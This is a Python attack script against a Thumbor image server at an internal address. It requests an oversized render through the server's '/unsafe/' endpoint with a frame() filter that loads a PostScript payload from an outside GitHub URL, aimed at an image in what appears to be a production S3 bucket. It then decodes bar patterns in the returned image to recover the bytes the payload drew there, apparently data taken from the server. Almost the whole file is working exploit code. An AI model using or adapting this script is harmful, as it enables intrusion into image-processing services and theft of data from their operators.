#!/usr/bin/env python3
# i31675 c5 template: trigger 10.32.250.179 thumbor frame(PS) at 26000x800 and decode bar output in container
import socket, json, time, base64, gzip

PS_URL = 'https://raw.githubusercontent.com/RGER-Wellbeing-Service/static-preview-assets/main/i31675_hello_p1jl3s.ps'
TAG = 'hello'
MAIN = 'https://wellbeing-production.s3.eu-west-1.amazonaws.com/undefined/2024-08-06/16-18-20-519_0ad1287d-590e-4d34-8881-4573e93c721b'
out = {}


def decode_bars_bytes(data, offset=3, unit=3, thr=128):
    from PIL import Image, ImageFile
    import io
    ImageFile.LOAD_TRUNCATED_IMAGES = True
    im = Image.open(io.BytesIO(data)).convert('L')
    w, h = im.size
    px = im.load()
    cols = []
    for x in range(w):
        dark = 0
        for y in range(h):
            if px[x, y] < thr:
                dark += 1
        cols.append(dark)
    runs = []
    i = 0
    while i < w:
        if cols[i] > 0:
            j = i
            while j < w and cols[j] > 0:
                j += 1
            hs = sorted(cols[i:j])
            med = hs[len(hs) // 2]
            runs.append((i, j, med))
            i = j
        else:
            i += 1
    vals = []
    for a, b, med in runs:
        if med <= offset:
            v = 0
        else:
            v = int(round((med - offset) / float(unit)))
        vals.append((a, b, med, v))
    return vals


def fetch(path, timeout=120, maxb=5000000):
    t0 = time.time()
    s = socket.create_connection(('10.32.250.179', 80), timeout=5)
    s.settimeout(timeout)
    s.sendall(('GET %s HTTP/1.1\r\nHost: 10.32.250.179\r\nUser-Agent: Mozilla/5.0\r\nConnection: close\r\n\r\n' % path).encode())
    d = b''
    while len(d) < maxb:
        try:
            x = s.recv(65536)
        except socket.timeout:
            d += b'<TIMEOUT>'
            break
        if not x:
            break
        d += x
    s.close()
    hd = d.split(b'\r\n\r\n', 1)[0].decode('latin1', 'replace').replace('\r', '|').replace('\n', '|')
    body = d.split(b'\r\n\r\n', 1)[1] if b'\r\n\r\n' in d else b''
    return hd, body, round(time.time() - t0, 2)


path = '/unsafe/26000x800/filters:frame(%s)/%s' % (PS_URL, MAIN)
try:
    hd, body, dt = fetch(path)
    out['status'] = hd[:250]
    out['len'] = len(body)
    out['dt'] = dt
    if len(body) > 1000:
        try:
            vals = decode_bars_bytes(body)
            bs = bytes(v for (a, b, med, v) in vals if v < 256)
            out['decoded_len'] = len(bs)
            out['decoded'] = bs.decode('utf8', 'replace')[:4000]
        except Exception as e:
            out['decode_err'] = '%r' % e
except Exception as e:
    out['err'] = '%r' % e

print(json.dumps(out, ensure_ascii=False)[:7500])
